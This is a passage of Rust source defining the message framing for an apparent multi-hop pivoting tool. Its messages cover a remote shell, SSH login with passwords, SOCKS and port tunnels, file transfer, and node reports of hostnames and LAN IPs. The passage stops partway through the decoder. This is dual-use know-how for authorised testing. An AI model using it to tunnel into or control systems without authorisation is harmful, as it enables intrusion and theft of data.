use bytes::{Buf, BufMut, Bytes, BytesMut};
use thiserror::Error;
use undertow_crypto::{
    chacha_open_random_nonce, chacha_seal_random_nonce, compress_adaptive, decompress_adaptive,
    CryptoError, AEAD_KEY_LEN,
};

pub mod fleet;
pub mod keyring;
pub mod socks5;

pub use keyring::{always_uses_bootstrap_envelope, is_bootstrap_envelope_allowed, E2eKeyring};
pub use undertow_crypto::{random_hex_id_10, Sha256Hasher};

pub const NODE_ID_LEN: usize = 10;
pub const FIXED_HEADER_PREFIX_LEN: usize = NODE_ID_LEN + NODE_ID_LEN + 2 + 4; // sender(10) + accepter(10) + msg_type(2) + route_len(4)
pub const HEADER_AAD_LEN: usize = NODE_ID_LEN + NODE_ID_LEN + 2;
pub const MAX_ROUTE_LEN: usize = 64 * 1024;
pub const MAX_PAYLOAD_LEN: usize = 64 * 1024 * 1024;

pub const ENVELOPE_BOOTSTRAP_PSK: u8 = 0x01;
pub const ENVELOPE_E2E_SESSION: u8 = 0x02;

pub const CONTROLLER_UUID: &str = "ctrl000000";
pub const TEMP_UUID: &str = "init000000";
pub const TEMP_ROUTE: &str = "";
/// Handshake greeting strings exchanged in `HI` frames (inside encrypted transport).
pub const HI_GREETING_ACTIVE: &str = "link-init";
pub const HI_GREETING_PASSIVE: &str = "link-ack";
/// Sentinel `FileStatReq::resume_offset` instructing the receiver to discard any `.undertow.part`
/// staging file and start a fresh overwrite from byte `0` (used when prefix SHA-256 differs).
pub const FILE_RESUME_FORCE_FRESH: u64 = u64::MAX;
/// `FileErr.error` code cancelling only the peer's outgoing download stream (preserves incoming uploads).
pub const FILE_ERR_CANCEL_DOWNLOAD: u16 = 2;
/// `FileErr.error` code cancelling only the peer's incoming upload slot (preserves outgoing downloads).
pub const FILE_ERR_CANCEL_UPLOAD: u16 = 3;

pub mod msg_type {
    pub const HI: u16 = 0;
    pub const UUID: u16 = 1;
    pub const CHILD_UUID_REQ: u16 = 2;
    pub const CHILD_UUID_RES: u16 = 3;
    pub const MY_INFO: u16 = 4;
    pub const MY_MEMO: u16 = 5;
    pub const SHELL_REQ: u16 = 6;
    pub const SHELL_RES: u16 = 7;
    pub const SHELL_COMMAND: u16 = 8;
    pub const SHELL_RESULT: u16 = 9;
    pub const SHELL_EXIT: u16 = 10;
    pub const LISTEN_REQ: u16 = 11;
    pub const LISTEN_RES: u16 = 12;
    pub const SSH_REQ: u16 = 13;
    pub const SSH_RES: u16 = 14;
    pub const SSH_COMMAND: u16 = 15;
    pub const SSH_RESULT: u16 = 16;
    pub const SSH_EXIT: u16 = 17;
    pub const SSHTUNNEL_REQ: u16 = 18;
    pub const SSHTUNNEL_RES: u16 = 19;
    pub const FILE_STAT_REQ: u16 = 20;
    pub const FILE_STAT_RES: u16 = 21;
    pub const FILE_DATA: u16 = 22;
    pub const FILE_ERR: u16 = 23;
    pub const FILE_DOWN_REQ: u16 = 24;
    pub const FILE_DOWN_RES: u16 = 25;
    pub const SOCKS_START: u16 = 26;
    pub const SOCKS_TCP_DATA: u16 = 27;
    pub const SOCKS_UDP_DATA: u16 = 28;
    pub const UDP_ASS_START: u16 = 29;
    pub const UDP_ASS_RES: u16 = 30;
    pub const SOCKS_TCP_FIN: u16 = 31;
    pub const SOCKS_READY: u16 = 32;
    pub const FORWARD_TEST: u16 = 33;
    pub const FORWARD_START: u16 = 34;
    pub const FORWARD_READY: u16 = 35;
    pub const FORWARD_DATA: u16 = 36;
    pub const FORWARD_FIN: u16 = 37;
    pub const BACKWARD_TEST: u16 = 38;
    pub const BACKWARD_START: u16 = 39;
    pub const BACKWARD_SEQ: u16 = 40;
    pub const BACKWARD_READY: u16 = 41;
    pub const BACKWARD_DATA: u16 = 42;
    pub const BACKWARD_FIN: u16 = 43;
    pub const BACKWARD_STOP: u16 = 44;
    pub const BACKWARD_STOP_DONE: u16 = 45;
    pub const CONNECT_START: u16 = 46;
    pub const CONNECT_DONE: u16 = 47;
    pub const NODE_OFFLINE: u16 = 48;
    pub const NODE_REONLINE: u16 = 49;
    pub const UPSTREAM_OFFLINE: u16 = 50;
    pub const UPSTREAM_REONLINE: u16 = 51;
    pub const SHUTDOWN: u16 = 52;
    pub const HEARTBEAT: u16 = 53;
    pub const HEARTBEAT_ACK: u16 = 54;
    pub const E2E_KEY_ANNOUNCE: u16 = 55;
    pub const E2E_KEY_ESTABLISH: u16 = 56;
    pub const SHELL_RESIZE: u16 = 57;
}

#[derive(Debug, Error)]
pub enum ProtocolError {
    #[error("node identifier must be exact 10 bytes, got {0}")]
    InvalidNodeIdLength(usize),
    #[error("truncated buffer: needed {needed} bytes, remaining {remaining}")]
    UnexpectedEof { needed: usize, remaining: usize },
    #[error("route length {0} exceeds maximum allowed {MAX_ROUTE_LEN}")]
    RouteTooLong(usize),
    #[error("payload length {0} exceeds maximum allowed {MAX_PAYLOAD_LEN}")]
    PayloadTooLong(u64),
    #[error("field length {0} overflows wire width")]
    FieldTooLong(usize),
    #[error("invalid UTF-8 string in protocol field: {0}")]
    InvalidUtf8(#[from] std::string::FromUtf8Error),
    #[error("unknown payload security envelope tag 0x{0:02x}")]
    InvalidEnvelopeTag(u8),
    #[error("missing active E2E session key for peer")]
    MissingE2eSession,
    #[error("rejected unauthenticated bootstrap downgrade for message type {0}")]
    DowngradeRejected(u16),
    #[error("crypto/compression failure: {0}")]
    Crypto(#[from] CryptoError),
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Header {
    pub sender: String,
    pub accepter: String,
    pub message_type: u16,
    pub route: String,
}

impl Header {
    pub fn new(
        sender: impl Into<String>,
        accepter: impl Into<String>,
        message_type: u16,
        route: impl Into<String>,
    ) -> Result<Self, ProtocolError> {
        let sender = sender.into();
        let accepter = accepter.into();
        if sender.len() != NODE_ID_LEN {
            return Err(ProtocolError::InvalidNodeIdLength(sender.len()));
        }
        if accepter.len() != NODE_ID_LEN {
            return Err(ProtocolError::InvalidNodeIdLength(accepter.len()));
        }
        let route = route.into();
        if route.len() > MAX_ROUTE_LEN {
            return Err(ProtocolError::RouteTooLong(route.len()));
        }
        Ok(Self {
            sender,
            accepter,
            message_type,
            route,
        })
    }

    /// Strips and returns the next downstream hop UUID from `self.route` (`:`-separated),
    /// mutating `self.route` in place to hold the remaining hops.
    pub fn pop_next_hop(&mut self) -> Option<String> {
        if self.route.is_empty() {
            return None;
        }
        match self.route.split_once(':') {
            Some((first, rest)) => {
                let next = first.to_string();
                self.route = rest.to_string();
                Some(next)
            }
            None => {
                let next = std::mem::take(&mut self.route);
                Some(next)
            }
        }
    }

    pub fn should_decrypt_for(&self, local_uuid: &str) -> bool {
        self.accepter == TEMP_UUID || local_uuid == CONTROLLER_UUID || local_uuid == self.accepter
    }

    /// Returns the 22-byte end-to-end invariant AAD (`sender || accepter || message_type`)
    /// authenticated by AEAD so intermediate relays cannot spoof sender/target IDs or message types.
    pub fn aad_bytes(&self) -> [u8; HEADER_AAD_LEN] {
        let mut aad = [0u8; HEADER_AAD_LEN];
        let s = self.sender.as_bytes();
        let a = self.accepter.as_bytes();
        let s_len = s.len().min(NODE_ID_LEN);
        let a_len = a.len().min(NODE_ID_LEN);
        aad[..s_len].copy_from_slice(&s[..s_len]);
        aad[NODE_ID_LEN..NODE_ID_LEN + a_len].copy_from_slice(&a[..a_len]);
        aad[NODE_ID_LEN * 2..].copy_from_slice(&self.message_type.to_be_bytes());
        aad
    }

    pub fn encode_with_payload_len(
        &self,
        payload_len: u64,
        dst: &mut BytesMut,
    ) -> Result<(), ProtocolError> {
        if self.sender.len() != NODE_ID_LEN {
            return Err(ProtocolError::InvalidNodeIdLength(self.sender.len()));
        }
        if self.accepter.len() != NODE_ID_LEN {
            return Err(ProtocolError::InvalidNodeIdLength(self.accepter.len()));
        }
        let route_bytes = self.route.as_bytes();
        let route_len = u32::try_from(route_bytes.len())
            .map_err(|_| ProtocolError::FieldTooLong(route_bytes.len()))?;

        dst.reserve(FIXED_HEADER_PREFIX_LEN + route_bytes.len() + 8);
        dst.put_slice(self.sender.as_bytes());
        dst.put_slice(self.accepter.as_bytes());
        dst.put_u16(self.message_type);
        dst.put_u32(route_len);
        dst.put_slice(route_bytes);
        dst.put_u64(payload_len);
        Ok(())
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Message {
    Hi {
        greeting: String,
        uuid: String,
        is_admin: u16,
        is_reconnect: u16,
    },
    Uuid {
        uuid: String,
    },
    ChildUuidReq {
        parent_uuid: String,
        ip: String,
    },
    ChildUuidRes {
        uuid: String,
    },
    MyInfo {
        uuid: String,
        username: String,
        hostname: String,
        memo: String,
        os: String,
        arch: String,
        lan_ips: Vec<String>,
    },
    MyMemo {
        memo: String,
    },
    ListenReq {
        method: u16,
        addr: String,
    },
    ListenRes {
        ok: u16,
    },
    ShellReq {
        start: u16,
    },
    ShellRes {
        ok: u16,
    },
    ShellCommand {
        command: Vec<u8>,
    },
    ShellResult {
        result: Vec<u8>,
    },
    ShellExit {
        ok: u16,
    },
    SSHReq {
        method: u16,
        addr: String,
        username: String,
        password: String,
        certificate: Vec<u8>,
    },
    SSHRes {
        ok: u16,
    },
    SSHCommand {
        command: Vec<u8>,
    },
    SSHResult {
        result: Vec<u8>,
    },
    SSHExit {
        ok: u16,
    },
    SSHTunnelReq {
        method: u16,
        addr: String,
        port: String,
        username: String,
        password: String,
        certificate: Vec<u8>,
    },
    SSHTunnelRes {
        ok: u16,
    },
    FileStatReq {
        filename: String,
        file_size: u64,
        slice_num: u64,
        resume_offset: u64,
    },
    FileStatRes {
        ok: u16,
        resume_offset: u64,
        resume_sha256: Option<[u8; 32]>,
    },
    FileData {
        data: Bytes,
    },
    FileErr {
        error: u16,
    },
    FileDownReq {
        file_path: String,
        filename: String,
        resume_offset: u64,
        resume_sha256: Option<[u8; 32]>,
    },
    FileDownRes {
        ok: u16,
    },
    SocksStart {
        username: String,
        password: String,
    },
    SocksTcpData {
        seq: u64,
        data: Bytes,
    },
    SocksUdpData {
        seq: u64,
        data: Bytes,
    },
    UdpAssStart {
        seq: u64,
        source_addr: String,
    },
    UdpAssRes {
        seq: u64,
        ok: u16,
        addr: String,
    },
    SocksTcpFin {
        seq: u64,
    },
    SocksReady {
        ok: u16,
    },
    ForwardTest {
        addr: String,
    },
    ForwardStart {
        seq: u64,
        addr: String,
    },
    ForwardReady {
        ok: u16,
    },
    ForwardData {
        seq: u64,
        data: Bytes,
    },
    ForwardFin {
        seq: u64,
    },
    BackwardTest {
        lport: String,
        rport: String,
    },
    BackwardStart {
        uuid: String,
        lport: String,
        rport: String,
    },
    BackwardSeq {
        seq: u64,
        rport: String,
    },
    BackwardReady {
        ok: u16,
    },
    BackwardData {
        seq: u64,
        data: Bytes,
    },
    BackwardFin {
        seq: u64,
    },
    BackwardStop {
        all: u16,
        rport: String,
    },
    BackwardStopDone {
        all: u16,
        uuid: String,
        rport: String,
    },
    ConnectStart {
        addr: String,
    },
    ConnectDone {
        ok: u16,
    },
    NodeOffline {
        uuid: String,
    },
    NodeReonline {
        parent_uuid: String,
        uuid: String,
        ip: String,
    },
    UpstreamOffline {
        ok: u16,
    },
    UpstreamReonline {
        ok: u16,
    },
    Shutdown {
        ok: u16,
    },
    Heartbeat {
        ping: u16,
    },
    HeartbeatAck {
        pong: u16,
    },
    E2eKeyAnnounce {
        node_eph_pub: [u8; 32],
        node_identity_pub: [u8; 32],
        signature: Vec<u8>,
    },
    E2eKeyEstablish {
        ctrl_eph_pub: [u8; 32],
        server_signature: Vec<u8>,
    },
    ShellResize {
        cols: u16,
        rows: u16,
    },
    /// Preserves unknown or unsupported message discriminants without crashing framing.
    Unsupported {
        message_type: u16,
        raw: Vec<u8>,
    },
}

impl Message {
    pub fn message_type(&self) -> u16 {
        use msg_type::*;
        match self {
            Self::Hi { .. } => HI,
            Self::Uuid { .. } => UUID,
            Self::ChildUuidReq { .. } => CHILD_UUID_REQ,
            Self::ChildUuidRes { .. } => CHILD_UUID_RES,
            Self::MyInfo { .. } => MY_INFO,
            Self::MyMemo { .. } => MY_MEMO,
            Self::ListenReq { .. } => LISTEN_REQ,
            Self::ListenRes { .. } => LISTEN_RES,
            Self::ShellReq { .. } => SHELL_REQ,
            Self::ShellRes { .. } => SHELL_RES,
            Self::ShellCommand { .. } => SHELL_COMMAND,
            Self::ShellResult { .. } => SHELL_RESULT,
            Self::ShellExit { .. } => SHELL_EXIT,
            Self::SSHReq { .. } => SSH_REQ,
            Self::SSHRes { .. } => SSH_RES,
            Self::SSHCommand { .. } => SSH_COMMAND,
            Self::SSHResult { .. } => SSH_RESULT,
            Self::SSHExit { .. } => SSH_EXIT,
            Self::SSHTunnelReq { .. } => SSHTUNNEL_REQ,
            Self::SSHTunnelRes { .. } => SSHTUNNEL_RES,
            Self::FileStatReq { .. } => FILE_STAT_REQ,
            Self::FileStatRes { .. } => FILE_STAT_RES,
            Self::FileData { .. } => FILE_DATA,
            Self::FileErr { .. } => FILE_ERR,
            Self::FileDownReq { .. } => FILE_DOWN_REQ,
            Self::FileDownRes { .. } => FILE_DOWN_RES,
            Self::SocksStart { .. } => SOCKS_START,
            Self::SocksTcpData { .. } => SOCKS_TCP_DATA,
            Self::SocksUdpData { .. } => SOCKS_UDP_DATA,
            Self::UdpAssStart { .. } => UDP_ASS_START,
            Self::UdpAssRes { .. } => UDP_ASS_RES,
            Self::SocksTcpFin { .. } => SOCKS_TCP_FIN,
            Self::SocksReady { .. } => SOCKS_READY,
            Self::ForwardTest { .. } => FORWARD_TEST,
            Self::ForwardStart { .. } => FORWARD_START,
            Self::ForwardReady { .. } => FORWARD_READY,
            Self::ForwardData { .. } => FORWARD_DATA,
            Self::ForwardFin { .. } => FORWARD_FIN,
            Self::BackwardTest { .. } => BACKWARD_TEST,
            Self::BackwardStart { .. } => BACKWARD_START,
            Self::BackwardSeq { .. } => BACKWARD_SEQ,
            Self::BackwardReady { .. } => BACKWARD_READY,
            Self::BackwardData { .. } => BACKWARD_DATA,
            Self::BackwardFin { .. } => BACKWARD_FIN,
            Self::BackwardStop { .. } => BACKWARD_STOP,
            Self::BackwardStopDone { .. } => BACKWARD_STOP_DONE,
            Self::ConnectStart { .. } => CONNECT_START,
            Self::ConnectDone { .. } => CONNECT_DONE,
            Self::NodeOffline { .. } => NODE_OFFLINE,
            Self::NodeReonline { .. } => NODE_REONLINE,
            Self::UpstreamOffline { .. } => UPSTREAM_OFFLINE,
            Self::UpstreamReonline { .. } => UPSTREAM_REONLINE,
            Self::Shutdown { .. } => SHUTDOWN,
            Self::Heartbeat { .. } => HEARTBEAT,
            Self::HeartbeatAck { .. } => HEARTBEAT_ACK,
            Self::E2eKeyAnnounce { .. } => E2E_KEY_ANNOUNCE,
            Self::E2eKeyEstablish { .. } => E2E_KEY_ESTABLISH,
            Self::ShellResize { .. } => SHELL_RESIZE,
            Self::Unsupported { message_type, .. } => *message_type,
        }
    }

    pub fn encode_payload(&self) -> Result<Vec<u8>, ProtocolError> {
        let mut buf = BytesMut::new();
        match self {
            Self::Hi {
                greeting,
                uuid,
                is_admin,
                is_reconnect,
            } => {
                put_str_u16(&mut buf, greeting)?;
                put_str_u16(&mut buf, uuid)?;
                buf.put_u16(*is_admin);
                buf.put_u16(*is_reconnect);
            }
            Self::Uuid { uuid } => {
                put_str_u16(&mut buf, uuid)?;
            }
            Self::ChildUuidReq { parent_uuid, ip } => {
                put_str_u16(&mut buf, parent_uuid)?;
                put_str_u16(&mut buf, ip)?;
            }
            Self::ChildUuidRes { uuid } => {
                put_str_u16(&mut buf, uuid)?;
            }
            Self::MyInfo {
                uuid,
                username,
                hostname,
                memo,
                os,
                arch,
                lan_ips,
            } => {
                put_str_u16(&mut buf, uuid)?;
                put_str_u64(&mut buf, username);
                put_str_u64(&mut buf, hostname);
                put_str_u64(&mut buf, memo);
                if !os.is_empty() || !arch.is_empty() || !lan_ips.is_empty() {
                    put_str_u16(&mut buf, os)?;
                    put_str_u16(&mut buf, arch)?;
                    let cnt = lan_ips.len().min(32);
                    buf.put_u16(cnt as u16);
                    for ip in lan_ips.iter().take(cnt) {
                        put_str_u16(&mut buf, ip)?;
                    }
                }
            }
            Self::MyMemo { memo } => {
                put_str_u64(&mut buf, memo);
            }
            Self::ListenReq { method, addr } => {
                buf.put_u16(*method);
                put_str_u64(&mut buf, addr);
            }
            Self::ListenRes { ok } => buf.put_u16(*ok),
            Self::ShellReq { start } => buf.put_u16(*start),
            Self::ShellRes { ok } => buf.put_u16(*ok),
            Self::ShellCommand { command } => put_bytes_u64(&mut buf, command),
            Self::ShellResult { result } => put_bytes_u64(&mut buf, result),
            Self::ShellExit { ok } => buf.put_u16(*ok),
            Self::SSHReq {
                method,
                addr,
                username,
                password,
                certificate,
            } => {
                buf.put_u16(*method);
                put_str_u16(&mut buf, addr)?;
                put_str_u64(&mut buf, username);
                put_str_u64(&mut buf, password);
                put_bytes_u64(&mut buf, certificate);
            }
            Self::SSHRes { ok } => buf.put_u16(*ok),
            Self::SSHCommand { command } => put_bytes_u64(&mut buf, command),
            Self::SSHResult { result } => put_bytes_u64(&mut buf, result),
            Self::SSHExit { ok } => buf.put_u16(*ok),
            Self::SSHTunnelReq {
                method,
                addr,
                port,
                username,
                password,
                certificate,
            } => {
                buf.put_u16(*method);
                put_str_u16(&mut buf, addr)?;
                put_str_u16(&mut buf, port)?;
                put_str_u64(&mut buf, username);
                put_str_u64(&mut buf, password);
                put_bytes_u64(&mut buf, certificate);
            }
            Self::SSHTunnelRes { ok } => buf.put_u16(*ok),
            Self::FileStatReq {
                filename,
                file_size,
                slice_num,
                resume_offset,
            } => {
                put_str_u32(&mut buf, filename)?;
                buf.put_u64(*file_size);
                buf.put_u64(*slice_num);
                if *resume_offset != 0 {
                    buf.put_u64(*resume_offset);
                }
            }
            Self::FileStatRes {
                ok,
                resume_offset,
                resume_sha256,
            } => {
                buf.put_u16(*ok);
                put_optional_resume_trailer(&mut buf, *resume_offset, resume_sha256.as_ref());
            }
            Self::FileData { data } => {
                put_bytes_u64(&mut buf, data);
            }
            Self::FileErr { error } => buf.put_u16(*error),
            Self::FileDownReq {
                file_path,
                filename,
                resume_offset,
                resume_sha256,
            } => {
                put_str_u32(&mut buf, file_path)?;
                put_str_u32(&mut buf, filename)?;
                put_optional_resume_trailer(&mut buf, *resume_offset, resume_sha256.as_ref());
            }
            Self::FileDownRes { ok } => buf.put_u16(*ok),
            Self::SocksStart { username, password } => {
                put_str_u64(&mut buf, username);
                put_str_u64(&mut buf, password);
            }
            Self::SocksTcpData { seq, data } => {
                buf.put_u64(*seq);
                put_bytes_u64(&mut buf, data);
            }
            Self::SocksUdpData { seq, data } => {
                buf.put_u64(*seq);
                put_bytes_u64(&mut buf, data);
            }
            Self::UdpAssStart { seq, source_addr } => {
                buf.put_u64(*seq);
                put_str_u16(&mut buf, source_addr)?;
            }
            Self::UdpAssRes { seq, ok, addr } => {
                buf.put_u64(*seq);
                buf.put_u16(*ok);
                put_str_u16(&mut buf, addr)?;
            }
            Self::SocksTcpFin { seq } => buf.put_u64(*seq),
            Self::SocksReady { ok } => buf.put_u16(*ok),
            Self::ForwardTest { addr } => put_str_u16(&mut buf, addr)?,
            Self::ForwardStart { seq, addr } => {
                buf.put_u64(*seq);
                put_str_u16(&mut buf, addr)?;
            }
            Self::ForwardReady { ok } => buf.put_u16(*ok),
            Self::ForwardData { seq, data } => {
                buf.put_u64(*seq);
                put_bytes_u64(&mut buf, data);
            }
            Self::ForwardFin { seq } => buf.put_u64(*seq),
            Self::BackwardTest { lport, rport } => {
                put_str_u16(&mut buf, lport)?;
                put_str_u16(&mut buf, rport)?;
            }
            Self::BackwardStart { uuid, lport, rport } => {
                put_str_u16(&mut buf, uuid)?;
                put_str_u16(&mut buf, lport)?;
                put_str_u16(&mut buf, rport)?;
            }
            Self::BackwardSeq { seq, rport } => {
                buf.put_u64(*seq);
                put_str_u16(&mut buf, rport)?;
            }
            Self::BackwardReady { ok } => buf.put_u16(*ok),
            Self::BackwardData { seq, data } => {
                buf.put_u64(*seq);
                put_bytes_u64(&mut buf, data);
            }
            Self::BackwardFin { seq } => buf.put_u64(*seq),
            Self::BackwardStop { all, rport } => {
                buf.put_u16(*all);
                put_str_u16(&mut buf, rport)?;
            }
            Self::BackwardStopDone { all, uuid, rport } => {
                buf.put_u16(*all);
                put_str_u16(&mut buf, uuid)?;
                put_str_u16(&mut buf, rport)?;
            }
            Self::ConnectStart { addr } => put_str_u16(&mut buf, addr)?,
            Self::ConnectDone { ok } => buf.put_u16(*ok),
            Self::NodeOffline { uuid } => put_str_u16(&mut buf, uuid)?,
            Self::NodeReonline {
                parent_uuid,
                uuid,
                ip,
            } => {
                put_str_u16(&mut buf, parent_uuid)?;
                put_str_u16(&mut buf, uuid)?;
                put_str_u16(&mut buf, ip)?;
            }
            Self::UpstreamOffline { ok } => buf.put_u16(*ok),
            Self::UpstreamReonline { ok } => buf.put_u16(*ok),
            Self::Shutdown { ok } => buf.put_u16(*ok),
            Self::Heartbeat { ping } => buf.put_u16(*ping),
            Self::HeartbeatAck { pong } => buf.put_u16(*pong),
            Self::E2eKeyAnnounce {
                node_eph_pub,
                node_identity_pub,
                signature,
            } => {
                buf.put_slice(node_eph_pub);
                buf.put_slice(node_identity_pub);
                put_bytes_u64(&mut buf, signature);
            }
            Self::E2eKeyEstablish {
                ctrl_eph_pub,
                server_signature,
            } => {
                buf.put_slice(ctrl_eph_pub);
                put_bytes_u64(&mut buf, server_signature);
            }
            Self::ShellResize { cols, rows } => {
                buf.put_u16(*cols);
                buf.put_u16(*rows);
            }
            Self::Unsupported { raw, .. } => buf.put_slice(raw),
        }
        Ok(buf.to_vec())
    }

    pub fn decode_payload(message_type: u16, src: &[u8]) -> Result<Self, ProtocolError> {
        Self::decode_payload_bytes(message_type, Bytes::copy_from_slice(src))
    }

    /// Zero-copy decoder accepting an owned `Bytes` buffer so bulk data frames (`FileData`,
    /// `ForwardData`, `BackwardData`, `SocksTcpData`, `SocksUdpData`) slice sub-ranges via
    /// `Bytes::split_to` with `O(1)` reference counting and zero extra heap allocation.
    pub fn decode_payload_bytes(message_type: u16, full: Bytes) -> Result<Self, ProtocolError> {
        use msg_type::*;
        let mut src: &[u8] = &full;
        let msg = match message_type {
            HI => Self::Hi {
                greeting: read_str_u16(&mut src)?,
                uuid: read_str_u16(&mut src)?,
                is_admin: read_u16(&mut src)?,
                is_reconnect: read_u16(&mut src)?,
            },
            UUID => Self::Uuid {
                uuid: read_str_u16(&mut src)?,
            },
            CHILD_UUID_REQ => Self::ChildUuidReq {
                parent_uuid: read_str_u16(&mut src)?,
                ip: read_str_u16(&mut src)?,
            },
            CHILD_UUID_RES => Self::ChildUuidRes {
                uuid: read_str_u16(&mut src)?,
            },
            MY_INFO => {
                let uuid = read_str_u16(&mut src)?;
                let username = read_str_u64(&mut src)?;
                let hostname = read_str_u64(&mut src)?;
                let memo = read_str_u64(&mut src)?;
                let (os, arch, lan_ips) = if src.is_empty() {
                    (String::new(), String::new(), Vec::new())
                } else {
                    let os = read_str_u16(&mut src)?;
                    let arch = read_str_u16(&mut src)?;
                    let cnt = usize::from(read_u16(&mut src)?).min(32);
                    let mut ips = Vec::with_capacity(cnt);
                    for _ in 0..cnt {
                        let ip = read_str_u16(&mut src)?;
                        if let Ok(parsed) = ip.parse::<std::net::IpAddr>() {
                            ips.push(parsed.to_string());
                        }
                    }
                    let is_safe_ident = |s: &str| {
                        s.len() <= 32
                            && s.bytes().all(|b| {
                                b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.')
                            })
                    };
                    let os_clean = if is_safe_ident(&os) {
                        os
                    } else {
                        String::new()
                    };
                    let arch_clean = if is_safe_ident(&arch) {
                        arch
                    } else {
                        String::new()
                    };
                    (os_clean, arch_clean, ips)
                };
                Self::MyInfo {
                    uuid,
                    username,
                    hostname,
                    memo,
                    os,
                    arch,
                    lan_ips,
                }
            }
            MY_MEMO => Self::MyMemo {
                memo: read_str_u64(&mut src)?,
            },
            LISTEN_REQ => Self::ListenReq {
                method: read_u16(&mut src)?,
                addr: read_str_u64(&mut src)?,
            },
            LISTEN_RES => Self::ListenRes {
                ok: read_u16(&mut src)?,
            },
            SHELL_REQ => Self::ShellReq {
                start: read_u16(&mut src)?,
            },
            SHELL_RES => Self::ShellRes {
                ok: read_u16(&mut src)?,
            },
            SHELL_COMMAND => Self::ShellCommand {
                command: read_bytes_u64(&mut src)?,
            },
            SHELL_RESULT => Self::ShellResult {
                result: read_bytes_u64(&mut src)?,
            },
            SHELL_EXIT => Self::ShellExit {
                ok: read_u16(&mut src)?,
            },
            SSH_REQ => Self::SSHReq {
                method: read_u16(&mut src)?,
                addr: read_str_u16(&mut src)?,
                username: read_str_u64(&mut src)?,
                password: read_str_u64(&mut src)?,
                certificate: read_bytes_u64(&mut src)?,
            },
            SSH_RES => Self::SSHRes {
                ok: read_u16(&mut src)?,
            },
            SSH_COMMAND => Self::SSHCommand {
                command: read_bytes_u64(&mut src)?,
            },
            SSH_RESULT => Self::SSHResult {
                result: read_bytes_u64(&mut src)?,
            },
            SSH_EXIT => Self::SSHExit {
                ok: read_u16(&mut src)?,
            },
            SSHTUNNEL_REQ => Self::SSHTunnelReq {
                method: read_u16(&mut src)?,
                addr: read_str_u16(&mut src)?,
                port: read_str_u16(&mut src)?,
                username: read_str_u64(&mut src)?,
                password: read_str_u64(&mut src)?,
                certificate: read_bytes_u64(&mut src)?,
            },
            SSHTUNNEL_RES => Self::SSHTunnelRes {
                ok: read_u16(&mut src)?,
            },
            FILE_STAT_REQ => {
                let filename = read_str_u32(&mut src)?;
                let file_size = read_u64(&mut src)?;
                let slice_num = read_u64(&mut src)?;
                let resume_offset = if src.len() >= 8 {
                    read_u64(&mut src)?
                } else {
                    0
                };
                Self::FileStatReq {
                    filename,
                    file_size,
                    slice_num,
                    resume_offset,
                }
            }
            FILE_STAT_RES => {
                let ok = read_u16(&mut src)?;
                let (resume_offset, resume_sha256) = read_optional_resume_trailer(&mut src)?;
                Self::FileStatRes {
                    ok,
                    resume_offset,
                    resume_sha256,
                }
            }
            FILE_DATA => Self::FileData {
                data: slice_zero_copy_bytes_u64(&full, &mut src)?,
            },
            FILE_ERR => Self::FileErr {
                error: read_u16(&mut src)?,
            },
            FILE_DOWN_REQ => {
                let file_path = read_str_u32(&mut src)?;
                let filename = read_str_u32(&mut src)?;
                let (resume_offset, resume_sha256) = read_optional_resume_trailer(&mut src)?;
                Self::FileDownReq {
                    file_path,
                    filename,
                    resume_offset,
                    resume_sha256,
                }
            }
            FILE_DOWN_RES => Self::FileDownRes {
                ok: read_u16(&mut src)?,
            },
            SOCKS_START => Self::SocksStart {
                username: read_str_u64(&mut src)?,
                password: read_str_u64(&mut src)?,
            },
            SOCKS_TCP_DATA => Self::SocksTcpData {
                seq: read_u64(&mut src)?,
                data: slice_zero_copy_bytes_u64(&full, &mut src)?,
            },
            SOCKS_UDP_DATA => Self::SocksUdpData {
                seq: read_u64(&mut src)?,
                data: slice_zero_copy_bytes_u64(&full, &mut src)?,
            },
            UDP_ASS_START => Self::UdpAssStart {
                seq: read_u64(&mut src)?,
                source_addr: read_str_u16(&mut src)?,
            },
            UDP_ASS_RES => Self::UdpAssRes {
                seq: read_u64(&mut src)?,
                ok: read_u16(&mut src)?,
                addr: read_str_u16(&mut src)?,
            },
            SOCKS_TCP_FIN => Self::SocksTcpFin {
                seq: read_u64(&mut src)?,
            },
            SOCKS_READY => Self::SocksReady {
                ok: read_u16(&mut src)?,
            },
            FORWARD_TEST => Self::ForwardTest {
                addr: read_str_u16(&mut src)?,
            },
            FORWARD_START => Self::ForwardStart {
                seq: read_u64(&mut src)?,
                addr: read_str_u16(&mut src)?,
            },
            FORWARD_READY => Self::ForwardReady {
                ok: read_u16(&mut src)?,
            },
            FORWARD_DATA => Self::ForwardData {
                seq: read_u64(&mut src)?,
                data: slice_zero_copy_bytes_u64(&full, &mut src)?,
            },
            FORWARD_FIN => Self::ForwardFin {
                seq: read_u64(&mut src)?,
            },
            BACKWARD_TEST => Self::BackwardTest {
                lport: read_str_u16(&mut src)?,
                rport: read_str_u16(&mut src)?,
            },
            BACKWARD_START => Self::BackwardStart {
                uuid: read_str_u16(&mut src)?,
                lport: read_str_u16(&mut src)?,
                rport: read_str_u16(&mut src)?,
            },
            BACKWARD_SEQ => Self::BackwardSeq {
                seq: read_u64(&mut src)?,
                rport: read_str_u16(&mut src)?,
            },
            BACKWARD_READY => Self::BackwardReady {
                ok: read_u16(&mut src)?,
            },
            BACKWARD_DATA => Self::BackwardData {
                seq: read_u64(&mut src)?,
                data: slice_zero_copy_bytes_u64(&full, &mut src)?,
            },
            BACKWARD_FIN => Self::BackwardFin {
                seq: read_u64(&mut src)?,
            },
            BACKWARD_STOP => Self::BackwardStop {
                all: read_u16(&mut src)?,
                rport: read_str_u16(&mut src)?,
            },
            BACKWARD_STOP_DONE => Self::BackwardStopDone {
                all: read_u16(&mut src)?,
                uuid: read_str_u16(&mut src)?,
                rport: read_str_u16(&mut src)?,
            },
            CONNECT_START => Self::ConnectStart {
                addr: read_str_u16(&mut src)?,
            },
            CONNECT_DONE => Self::ConnectDone {
                ok: read_u16(&mut src)?,
            },
            NODE_OFFLINE => Self::NodeOffline {
                uuid: read_str_u16(&mut src)?,
            },
            NODE_REONLINE => Self::NodeReonline {
                parent_uuid: read_str_u16(&mut src)?,
                uuid: read_str_u16(&mut src)?,
                ip: read_str_u16(&mut src)?,
            },
            UPSTREAM_OFFLINE => Self::UpstreamOffline {
                ok: read_u16(&mut src)?,
            },
            UPSTREAM_REONLINE => Self::UpstreamReonline {
                ok: read_u16(&mut src)?,
            },
            SHUTDOWN => Self::Shutdown {
